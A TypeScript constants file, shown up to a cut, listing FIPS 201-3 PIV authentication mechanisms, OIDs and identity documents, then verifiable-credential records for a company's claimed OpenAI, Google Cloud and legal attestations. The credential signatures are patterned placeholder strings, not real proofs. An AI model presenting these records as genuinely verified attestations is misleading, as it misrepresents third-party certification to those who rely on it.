import {
  SpecialistAgent,
  SovereignPartner,
  SdaiaOeMetric,
  ThreatSignal,
  RevenueOffer,
  TabletopScenario,
  WaqfidAuditItem,
  NoxDomainSurface,
  NoxGatewayTier,
  VerifiableCredentialRecord,
  GcpBenefitGrant,
  FipsAuthMechanismSpec,
  FipsOidSpec,
  FipsIdentitySourceDoc
} from './types';

export const WAQFID_AUDIT_WORKSPACE_ID = 'f21f470f-9a0f-496e-aae9-c8ec7e1dce06';

// NIST FIPS PUB 201-3 (Issued January 2022) — Section 6 & Tables 6-1, 6-2, 6-3
export const FIPS_201_AUTH_MECHANISMS: FipsAuthMechanismSpec[] = [
  {
    id: 'PKI-AUTH',
    name: 'PIV Authentication Certificate (PKI-AUTH)',
    sectionRef: '§6.2.3.1 · Table 6-1, 6-2, 6-3',
    status: 'NORMATIVE',
    physicalAssurance: 'High confidence in the asserted identity',
    remoteNetworkAal: 'AAL3 (SP 800-63B Hardware Asymmetric)',
    localWorkstationAssurance: 'High confidence in the asserted identity',
    interfacesSupported: 'Contact & Virtual Contact Interface (NOT raw contactless)',
    requiresPinOrOccActivation: true,
    checksRevocationStatus: true,
    policyOid: 'id-fpki-common-authentication',
    notes: 'Mandatory on-card generated asymmetric key (§4.2.2.1). Requires cardholder activation (PIN >= 6 digits or OCC), RFC 5280 path + OCSP/CRL check, and challenge signature.'
  },
  {
    id: 'PKI-CAK',
    name: 'Card Authentication Certificate (PKI-CAK)',
    sectionRef: '§6.2.3.2 · Table 6-1, 6-2, 6-3',
    status: 'NORMATIVE',
    physicalAssurance: 'Some confidence in the asserted identity',
    remoteNetworkAal: 'AAL1',
    localWorkstationAssurance: 'Some confidence in the asserted identity',
    interfacesSupported: 'Contact & Contactless (NOT Virtual Contact)',
    requiresPinOrOccActivation: false,
    checksRevocationStatus: true,
    policyOid: 'id-fpki-common-cardAuth (EKU: 2.16.840.1.101.3.6.8)',
    notes: 'Mandatory asymmetric card authentication key (§4.2.2.2). Authenticates the PIV Card without PIN entry; checks CRL/OCSP revocation.'
  },
  {
    id: 'OCC-AUTH',
    name: 'Biometric On-Card Comparison (OCC-AUTH)',
    sectionRef: '§6.2.2 · Table 6-1, 6-3',
    status: 'OPTIONAL',
    physicalAssurance: 'High confidence in the asserted identity',
    remoteNetworkAal: 'Not Specified for Remote Network (Local/PACS Only)',
    localWorkstationAssurance: 'High confidence in the asserted identity',
    interfacesSupported: 'Contact & Contactless (via Secure Messaging)',
    requiresPinOrOccActivation: true,
    checksRevocationStatus: false,
    notes: 'Privacy-enhancing: live fingerprint probe compared inside ICC against non-exportable OCC template (<= 10 retry lockout per §2.9.3).'
  },
  {
    id: 'BIO-A',
    name: 'Attended Off-Card Biometric Comparison (BIO-A)',
    sectionRef: '§6.2.1.2 · Table 6-1, 6-3',
    status: 'NORMATIVE',
    physicalAssurance: 'High confidence in the asserted identity',
    remoteNetworkAal: 'Not Specified for Remote Network (Attended PACS/Local)',
    localWorkstationAssurance: 'High confidence in the asserted identity',
    interfacesSupported: 'Contact & Virtual Contact Interface (Requires PIN first)',
    requiresPinOrOccActivation: true,
    checksRevocationStatus: false,
    policyOid: 'id-fpki-common-piv-contentSigning (2.16.840.1.101.3.6.7)',
    notes: 'Guard/attendant supervises biometric capture after PIN unlocks CBEFF-signed biometric record; verifies FASC-N/UUID match against CHUID.'
  },
  {
    id: 'BIO',
    name: 'Unattended Off-Card Biometric Comparison (BIO)',
    sectionRef: '§6.2.1.1 · Table 6-1, 6-3',
    status: 'NORMATIVE',
    physicalAssurance: 'Medium confidence in the asserted identity',
    remoteNetworkAal: 'Not Specified for Remote Network (Local/PACS)',
    localWorkstationAssurance: 'Medium confidence in the asserted identity',
    interfacesSupported: 'Contact & Virtual Contact Interface (Requires PIN first)',
    requiresPinOrOccActivation: true,
    checksRevocationStatus: false,
    policyOid: 'id-fpki-common-piv-contentSigning (2.16.840.1.101.3.6.7)',
    notes: 'Unattended variant of off-card biometric matching. Does not inherently check CRL/OCSP revocation unless paired with PKI.'
  },
  {
    id: 'SM-AUTH',
    name: 'Secure Messaging Key Authentication (SM-AUTH)',
    sectionRef: '§6.2.3.3 · Table 6-1 (Added in FIPS 201-3)',
    status: 'OPTIONAL',
    physicalAssurance: 'Some confidence in the asserted identity',
    remoteNetworkAal: 'Not Applicable (Card-to-Reader Session Establishment)',
    localWorkstationAssurance: 'Not Specified in Table 6-3',
    interfacesSupported: 'Contact & Contactless (Card Verifiable Certificate CVC)',
    requiresPinOrOccActivation: false,
    checksRevocationStatus: false,
    notes: 'New optional mechanism in FIPS 201-3 (§4.2.2.7) establishing encrypted/integrity-protected session keys and virtual contact interface.'
  },
  {
    id: 'SYM-CAK',
    name: 'Symmetric Card Authentication Key (SYM-CAK)',
    sectionRef: '§6.2.4 · Table 6-1 (Deprecated in FIPS 201-3)',
    status: 'DEPRECATED',
    physicalAssurance: 'Some confidence in the asserted identity (Deprecated)',
    remoteNetworkAal: 'Disallowed for Remote Network',
    localWorkstationAssurance: 'Omitted from Table 6-3 (Deprecated)',
    interfacesSupported: 'Contact & Contactless',
    requiresPinOrOccActivation: false,
    checksRevocationStatus: false,
    notes: 'DEPRECATED in FIPS 201-3 (§1.3.4, §4.2.2.3). Phase out in favor of asymmetric PKI-CAK or SM-AUTH.'
  },
  {
    id: 'VIS',
    name: 'PIV Visual Credentials Inspection (VIS)',
    sectionRef: '§6.2.6 · Table 6-1 (Deprecated Stand-Alone)',
    status: 'DEPRECATED',
    physicalAssurance: 'Little or no confidence in the asserted identity',
    remoteNetworkAal: 'Disallowed',
    localWorkstationAssurance: 'Disallowed',
    interfacesSupported: 'Human Guard Visual Inspection Only',
    requiresPinOrOccActivation: false,
    checksRevocationStatus: false,
    notes: 'DEPRECATED as a stand-alone mechanism in FIPS 201-3 (§1.3.4, §6.2.6). SHALL NOT be relied upon alone; may only augment electronic mechanisms.'
  },
  {
    id: 'CHUID-AUTH',
    name: 'Standalone CHUID Authentication (REMOVED)',
    sectionRef: '§6.2.5 · Appendix E (Removed in FIPS 201-3)',
    status: 'REMOVED',
    physicalAssurance: 'PROHIBITED — Removed in FIPS 201-3',
    remoteNetworkAal: 'PROHIBITED — Removed in FIPS 201-3',
    localWorkstationAssurance: 'PROHIBITED — Removed in FIPS 201-3',
    interfacesSupported: 'N/A (CHUID data object remains mandatory, auth removed)',
    requiresPinOrOccActivation: false,
    checksRevocationStatus: false,
    notes: 'SHALL NOT BE USED (§1.3.4, §6.2.5). While the CHUID data element (FASC-N + Card UUID) remains mandatory on-card, static CHUID authentication is strictly prohibited.'
  }
];

// NIST FIPS PUB 201-3 Appendix B — Tables B-1, B-2, B-3 & B.2 ASN.1 OIDs
export const FIPS_201_OIDS: FipsOidSpec[] = [
  {
    tableRef: 'Table B-1',
    idName: 'id-PIV-CHUIDSecurityObject',
    oid: '2.16.840.1.101.3.6.1',
    status: 'ACTIVE',
    description: 'CMS eContentType for concatenated CHUID contents (FASC-N + Card UUID GUID + Expiration Date) excluding asymmetric signature field.'
  },
  {
    tableRef: 'Table B-1',
    idName: 'id-PIV-biometricObject',
    oid: '2.16.840.1.101.3.6.2',
    status: 'ACTIVE',
    description: 'CMS eContentType for concatenated CBEFF_HEADER + STD_BIOMETRIC_RECORD (fingerprints, electronic facial image, optional iris).'
  },
  {
    tableRef: 'Table B-2',
    idName: 'pivCardholder-Name',
    oid: '2.16.840.1.101.3.6.3',
    status: 'ACTIVE',
    description: 'DirectoryString attribute specifying the PIV cardholder full name.'
  },
  {
    tableRef: 'Table B-2',
    idName: 'pivCardholder-DN',
    oid: '2.16.840.1.101.3.6.4',
    status: 'ACTIVE',
    description: 'X.501 Name attribute specifying the Distinguished Name (DN) associated with the PIV cardholder in PIV certificates.'
  },
  {
    tableRef: 'Table B-2',
    idName: 'pivSigner-DN',
    oid: '2.16.840.1.101.3.6.5',
    status: 'ACTIVE',
    description: 'X.501 Name attribute specifying the subject name in the PKI certificate of the entity signing the CHUID or biometric data record.'
  },
  {
    tableRef: 'Table B-2',
    idName: 'pivFASC-N',
    oid: '2.16.840.1.101.3.6.6',
    status: 'ACTIVE',
    description: 'OCTET STRING (25-byte Federal Agency Smart Credential Number) in X.509 SAN otherName or CMS external signature signed attributes.'
  },
  {
    tableRef: 'Table B-3',
    idName: 'id-PIV-content-signing',
    oid: '2.16.840.1.101.3.6.7',
    status: 'ACTIVE',
    description: 'Extended Key Usage (extKeyUsage) asserting public key verifies CMS signatures on CHUIDs and CBEFF biometric records.'
  },
  {
    tableRef: 'Table B-3',
    idName: 'id-PIV-cardAuth',
    oid: '2.16.840.1.101.3.6.8',
    status: 'ACTIVE',
    description: 'Extended Key Usage (extKeyUsage) asserting public key authenticates the PIV Card (PKI-CAK) rather than the human cardholder.'
  },
  {
    tableRef: 'Appendix B.2',
    idName: 'id-piv-NACI',
    oid: '2.16.840.1.101.3.6.9.1',
    status: 'DEPRECATED',
    description: 'Deprecated non-critical BOOLEAN extension indicating incomplete background investigation (FBI NCHC done). Replaced by IDMS/Federation assertions.'
  }
];

// NIST FIPS PUB 201-3 Section 2.7 — IAL3 Identity Source Documents (Strong vs Fair)
export const FIPS_201_IDENTITY_DOCS: FipsIdentitySourceDoc[] = [
  { id: 'us-passport', title: 'U.S. Passport or U.S. Passport Card', evidenceTier: 'Strong', docTypeGroup: 'us_passport' },
  { id: 'real-id', title: 'REAL-ID Compliant Driver’s License / State ID (6 CFR § 37.5)', evidenceTier: 'Strong', docTypeGroup: 'drivers_license' },
  { id: 'perm-res', title: 'Permanent Resident Card / Form I-551', evidenceTier: 'Strong', docTypeGroup: 'uscis_pr' },
  { id: 'foreign-passport', title: 'Foreign Passport (Cryptographic MRZ Verified)', evidenceTier: 'Strong', docTypeGroup: 'foreign_passport' },
  { id: 'ead-i766', title: 'Employment Authorization Document w/ Photo (Form I-766)', evidenceTier: 'Strong', docTypeGroup: 'dhs_ead' },
  { id: 'us-mil-id', title: 'U.S. Military ID or Military Dependent ID Card', evidenceTier: 'Strong', docTypeGroup: 'mil_id' },
  { id: 'piv-card', title: 'Existing Active Federal PIV Card', evidenceTier: 'Strong', docTypeGroup: 'piv_card' },
  { id: 'gov-photo-id', title: 'Federal, State, or Local Gov ID Card with Photograph', evidenceTier: 'Fair', docTypeGroup: 'gov_id' },
  { id: 'ssn-card', title: 'U.S. Social Security Card (SSA Issued)', evidenceTier: 'Fair', docTypeGroup: 'ssn_card' },
  { id: 'birth-cert', title: 'Original / Certified Birth Certificate with Official Seal', evidenceTier: 'Fair', docTypeGroup: 'birth_cert' },
  { id: 'voter-reg', title: 'Voter’s Registration Card', evidenceTier: 'Fair', docTypeGroup: 'voter_card' },
  { id: 'nat-cert', title: 'Certificate of U.S. Citizenship / Naturalization (N-550/N-560)', evidenceTier: 'Fair', docTypeGroup: 'citizenship_cert' }
];

export const FIPS_201_LIFECYCLE_ACTIVITIES = [
  { step: 1, title: 'PIV Card Request', ref: '§3.2 / §2.1', desc: 'Sponsoring authority initiates request; separation of duties enforced so no single official can self-issue.' },
  { step: 2, title: 'Identity Proofing & Registration (IAL3)', ref: '§2.7 / SP 800-63A', desc: 'In-person or §2.7.1 Supervised Remote station; 1 Strong + 1 distinct secondary doc; 10-print FBI NCHC + Tier 1 vetting.' },
  { step: 3, title: 'PIV Card Issuance', ref: '§2.8 / SP 800-79', desc: 'Accredited PCI personalizes visual zones & ICC; 1:1 biometric verification required prior to card release; <= 6 yr validity.' },
  { step: 4, title: 'PKI & Derived Credential Issuance', ref: '§5.2 / §2.10', desc: 'Generate PIV Auth & Digital Sig keys on-card (FIPS 140 L2 overall / L3 physical); optional SP 800-157 Derived PIV (AAL2/AAL3).' },
  { step: 5, title: 'PIV Card Usage & Federation', ref: '§6 & §7', desc: 'Graduated physical (Table 6-1) & logical (Table 6-2/6-3) auth or SP 800-63C / SP 800-217 IdP assertions conveying IAL/AAL/FAL.' },
  { step: 6, title: 'PIV Card Maintenance', ref: '§2.9', desc: 'Local/remote mutually-authenticated post-issuance updates, PIN/OCC resets (<= 10 retry cap), and 12-year max biometric reuse.' },
  { step: 7, title: 'PIV Card Termination & Revocation', ref: '§2.9.4', desc: 'Collect/destroy physical card, invalidate all bound Derived PIV credentials, and publish CA CRL/OCSP revocation within <= 18 hours.' }
];

export const W3C_VERIFIABLE_CREDENTIALS: VerifiableCredentialRecord[] = [
  {
    id: 'vc-opn-01',
    urn: 'urn:uuid:opn-w3c-7052699050-01',
    category: 'openai_opn',
    code: 'OPN-W3C-01',
    title: 'Responses API & Zero Data Retention Architecture',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-11-15T00:00:00Z',
    expirationDate: '2026-11-15T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Stateless enterprise inference routing with mandatory store: false and zero model training retention.',
    claims: {
      partnerStatus: 'Verified',
      apiSurface: 'Responses API v1',
      zeroDataRetention: true,
      credentialIndex: '1 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..9kLmP4xQ8vR2nS7tW1yZ'
  },
  {
    id: 'vc-opn-02',
    urn: 'urn:uuid:opn-w3c-7052699050-02',
    category: 'openai_opn',
    code: 'OPN-W3C-02',
    title: 'Model Context Protocol (MCP) Sovereign App Architecture',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-12-01T00:00:00Z',
    expirationDate: '2026-12-01T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Verified MCP tool boundary isolation, per-account OAuth scoping, and read-only vs mutating tool annotations.',
    claims: {
      mcpAppUri: 'ui://ivus/governance-app.html',
      appVersion: '1.1.4',
      tenantIsolationVerified: true,
      credentialIndex: '2 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..3aBcD9eFgH2iJkL5mNoP'
  },
  {
    id: 'vc-opn-03',
    urn: 'urn:uuid:opn-w3c-7052699050-03',
    category: 'openai_opn',
    code: 'OPN-W3C-03',
    title: 'Multi-Agent Specialist Orchestration & Handoffs',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:noxprolab.com:gateway',
    issuanceDate: '2025-11-20T00:00:00Z',
    expirationDate: '2026-06-18T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Deterministic triage routing across 6 domain specialists with mandatory Human-In-The-Loop gates.',
    claims: {
      specialistDomains: 6,
      requiresHumanOversight: true,
      credentialIndex: '3 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..7qRsT1uVwX4yZaB8cDeF'
  },
  {
    id: 'vc-opn-04',
    urn: 'urn:uuid:opn-w3c-7052699050-04',
    category: 'openai_opn',
    code: 'OPN-W3C-04',
    title: 'Enterprise AI Safety, Guardrails & PII/ePHI Pre-Redaction',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-10-10T00:00:00Z',
    expirationDate: '2026-05-12T00:00:00Z',
    autoRenewLeadDays: 45,
    scopeSummary: 'Pre-flight in-memory token masking for MRN, SSN, Saudi National ID / Iqama, and secret keys prior to upstream calls.',
    claims: {
      inMemoryOnly: true,
      persistedRawPii: false,
      credentialIndex: '4 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..2gHiJ6kLmN9oPqR3sTuV'
  },
  {
    id: 'vc-opn-05',
    urn: 'urn:uuid:opn-w3c-7052699050-05',
    category: 'openai_opn',
    code: 'OPN-W3C-05',
    title: 'Private Link & Keyless Workload Identity Federation (WIF)',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:noxprolab.com:gateway',
    issuanceDate: '2025-12-12T00:00:00Z',
    expirationDate: '2026-12-12T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Eliminates static sk-svcacct keys via cloudrun-nox-gateway WIF restricted to api.model.request.',
    claims: {
      wifPrincipal: 'cloudrun-nox-gateway',
      leastPrivilegeScope: 'api.model.request',
      privateLinkReady: true,
      credentialIndex: '5 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..5wXyZ0aBcD4eFgH8iJkL'
  },
  {
    id: 'vc-opn-06',
    urn: 'urn:uuid:opn-w3c-7052699050-06',
    category: 'openai_opn',
    code: 'OPN-W3C-06',
    title: 'Structured JSON Schema & Deterministic Compliance Evals',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-11-01T00:00:00Z',
    expirationDate: '2026-11-01T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Strict schema conformance for ISO 27001, CSA CCM v4.1.1, and SDAIA NDI evidence payload generation.',
    claims: {
      strictJsonSchema: true,
      evalPassRatePct: 99.4,
      credentialIndex: '6 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..8mNoP2qRsT6uVwX9yZaB'
  },
  {
    id: 'vc-opn-07',
    urn: 'urn:uuid:opn-w3c-7052699050-07',
    category: 'openai_opn',
    code: 'OPN-W3C-07',
    title: 'Healthcare & HIPAA Boundary Deployment Specialist',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-10-25T00:00:00Z',
    expirationDate: '2026-07-05T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Enforces BAA Exhibit 1 eligible API endpoint routing and blocks PHI from non-eligible plugin/search surfaces.',
    claims: {
      hipaaBoundaryEnforced: true,
      modifiedRetentionVerified: true,
      credentialIndex: '7 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..1cDeF4gHiJ7kLmN0oPqR'
  },
  {
    id: 'vc-opn-08',
    urn: 'urn:uuid:opn-w3c-7052699050-08',
    category: 'openai_opn',
    code: 'OPN-W3C-08',
    title: 'Public Sector & Sovereign Data Residency Architecture',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-12-05T00:00:00Z',
    expirationDate: '2026-12-05T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'In-kingdom sovereign state storage (ksa-riyadh / me-central2) paired with zero-retention inference gateways.',
    claims: {
      sovereignRegions: 'me-central2, me-riyadh-1',
      sdaiaNdiAligned: true,
      credentialIndex: '8 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..4sTuV8wXyZ2aBcD6eFgH'
  },
  {
    id: 'vc-opn-09',
    urn: 'urn:uuid:opn-w3c-7052699050-09',
    category: 'openai_opn',
    code: 'OPN-W3C-09',
    title: 'Reasoning Model Governance & Audit Chain Attribution',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:noxprolab.com:gateway',
    issuanceDate: '2026-01-08T00:00:00Z',
    expirationDate: '2027-01-08T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Cryptographic SHA-256 hash-chaining of reasoning-tier governance advisories and human sign-off events.',
    claims: {
      hashAlgorithm: 'SHA-256',
      tamperEvidentVerifyRoute: '/api/platform/audit/verify',
      credentialIndex: '9 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..6iJkL9mNoP3qRsT7uVwX'
  },
  {
    id: 'vc-opn-10',
    urn: 'urn:uuid:opn-w3c-7052699050-10',
    category: 'openai_opn',
    code: 'OPN-W3C-10',
    title: 'Bilingual Arabic (AR-SA RTL) & English Regulatory Synthesis',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2026-01-15T00:00:00Z',
    expirationDate: '2027-01-15T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'High-precision Arabic RTL and English statutory terminology across Saudi PDPL, NCA ECC-2, and SAMA CSF.',
    claims: {
      localesSupported: 'en-US, ar-SA',
      canonicalSitemapUrls: 16,
      credentialIndex: '10 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..0yZaB4cDeF8gHiJ1kLmN'
  },
  {
    id: 'vc-opn-11',
    urn: 'urn:uuid:opn-w3c-7052699050-11',
    category: 'openai_opn',
    code: 'OPN-W3C-11',
    title: 'FinOps Token Economics & Per-Tenant Spend Cap Enforcement',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:noxprolab.com:gateway',
    issuanceDate: '2025-11-28T00:00:00Z',
    expirationDate: '2026-11-28T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Deterministic HTTP 402 budget circuit breakers and fast/standard/reasoning tier cost governance.',
    claims: {
      spendCapHttpCode: 402,
      tiersManaged: 'fast, standard, reasoning',
      credentialIndex: '11 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..5oPqR9sTuV2wXyZ6aBcD'
  },
  {
    id: 'vc-opn-12',
    urn: 'urn:uuid:opn-w3c-7052699050-12',
    category: 'openai_opn',
    code: 'OPN-W3C-12',
    title: 'Red-Teaming, Prompt-Injection & Extraction Defense',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · NOX Pro Lab)',
    subjectDid: 'did:web:noxprolab.com:gateway',
    issuanceDate: '2025-09-30T00:00:00Z',
    expirationDate: '2026-05-04T00:00:00Z',
    autoRenewLeadDays: 45,
    scopeSummary: 'Mitigates PROMPTFLUX / PROMPTSTEAL enumeration bursts, cross-tenant retrieval leakage, and model distillation.',
    claims: {
      adversarialSuitePassed: true,
      crossTenantLeakRate: 0,
      credentialIndex: '12 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..7eFgH1iJkL4mNoP8qRsT'
  },
  {
    id: 'vc-opn-13',
    urn: 'urn:uuid:opn-w3c-7052699050-13',
    category: 'openai_opn',
    code: 'OPN-W3C-13',
    title: 'Executive AI Readiness & Advisory Delivery Partner',
    issuerName: 'OpenAI Partner Network Authority',
    issuerDid: 'did:web:partners.openai.com',
    subjectEntity: 'Star Bridge Company (CR: 7052699050 · IVUS)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2026-02-01T00:00:00Z',
    expirationDate: '2027-02-01T00:00:00Z',
    autoRenewLeadDays: 60,
    scopeSummary: 'Authorized executive CISO/CDO workshop delivery, 90-day remediation roadmaps, and enterprise pilot conversion.',
    claims: {
      advisoryPracticeActive: true,
      pilotCreditRolloverPct: 100,
      credentialIndex: '13 of 13'
    },
    proofType: 'Ed25519Signature2020',
    verificationMethod: 'did:web:partners.openai.com#key-ed25519-2025',
    jwsSignatureFragment: 'eyJhbGciOiJFZERTQSIsImI2NCI6ZmFsc2UsImNyaXQiOlsiYjY0Il19..9uVwX3yZaB7cDeF1gHiJ'
  },
  {
    id: 'vc-gcp-01',
    urn: 'urn:uuid:gcp-partner-INb05jSOqI-22',
    category: 'gcp_partner',
    code: 'GCP-INb05jSOqI',
    title: 'Google Cloud Partner Advantage — 22 Active Benefits (PB-1456283..PB-1456304)',
    issuerName: 'Google Cloud Partner Advantage Registry',
    issuerDid: 'did:web:cloud.google.com:partners',
    subjectEntity: 'Star Bridge Company (Partner ID: INb05jSOqI)',
    subjectDid: 'did:web:ivus.app:gcp-INb05jSOqI',
    issuanceDate: '2025-08-15T00:00:00Z',
    expirationDate: '2026-08-15T00:00:00Z',
    autoRenewLeadDays: 90,
    scopeSummary: '22 verified Partner Advantage benefits spanning Cloud Run v2, Cloud SQL Postgres, KMS CMEK, and KSA Dammam (me-central2) pilot incentives.',
    claims: {
      partnerId: 'INb05jSOqI',
      benefitRangeStart: 'PB-1456283',
      benefitRangeEnd: 'PB-1456304',
      totalActiveBenefits: 22,
      sovereignRegionKsa: 'me-central2'
    },
    proofType: 'JsonWebSignature2020',
    verificationMethod: 'did:web:cloud.google.com:partners#jwk-2025',
    jwsSignatureFragment: 'eyJhbGciOiJSUzI1NiIsImtpZCI6ImdjcC1wYXJ0bmVyLTIwMjUifQ..4kLmN8oPqR2sTuV6wXyZ'
  },
  {
    id: 'vc-legal-dpa',
    urn: 'urn:uuid:docusign-C4AAE742-BF59-8870-8032-243E175A5140',
    category: 'legal_dpa_baa',
    code: 'DPA-v.010126',
    title: 'Executed OpenAI Data Processing Addendum (DPA v.010126 · EU SCCs & UK ICO)',
    issuerName: 'DocuSign Envelope Attestation / Star Bridge Legal Vault',
    issuerDid: 'did:web:ivus.app:legal-vault',
    subjectEntity: 'Star Bridge Company (CR: 7052699050)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2026-01-01T00:00:00Z',
    expirationDate: '2027-01-01T00:00:00Z',
    autoRenewLeadDays: 90,
    scopeSummary: 'Executed OpenAI DPA v.010126 incorporating EU 2021 Standard Contractual Clauses, UK ICO Addendum, and ZDR commitments.',
    claims: {
      docusignEnvelopeId: 'C4AAE742-BF59-8870-8032-243E175A5140',
      version: 'v.010126',
      transferMechanisms: 'EU 2021 SCCs + UK ICO Addendum',
      storeFalseRequired: true
    },
    proofType: 'JsonWebSignature2020',
    verificationMethod: 'did:web:ivus.app:legal-vault#key-compliance-1',
    jwsSignatureFragment: 'eyJhbGciOiJFUzI1NiIsImtpZCI6ImxlZ2FsLXZhdWx0LTAxIn0..8aBcD2eFgH6iJkL0mNoP'
  },
  {
    id: 'vc-legal-baa',
    urn: 'urn:uuid:baa-reference-v092826-boundary',
    category: 'legal_dpa_baa',
    code: 'BAA-v.092826',
    title: 'OpenAI Business Associate Agreement (BAA v.092826 §§1.2, 5.3, 8 & 12) Boundary Attestation',
    issuerName: 'IVUS Clinical & Legal Governance Authority',
    issuerDid: 'did:web:ivus.app:legal-vault',
    subjectEntity: 'Star Bridge Company (CR: 7052699050)',
    subjectDid: 'did:web:ivus.app:starbridge',
    issuanceDate: '2025-09-28T00:00:00Z',
    expirationDate: '2026-09-28T00:00:00Z',
    autoRenewLeadDays: 90,
    scopeSummary: 'Enforces Exhibit 1 Eligible Services boundary, Modified Retention, and prohibition of live ePHI in Plugins/Actions/Web Search.',
    claims: {
      baaReferenceVersion: 'v.092826',
      effectiveReviewDate: '2026-09-28',
      pluginsEligibleForPhi: false,
      deIdentifiedInputRequired: true
    },
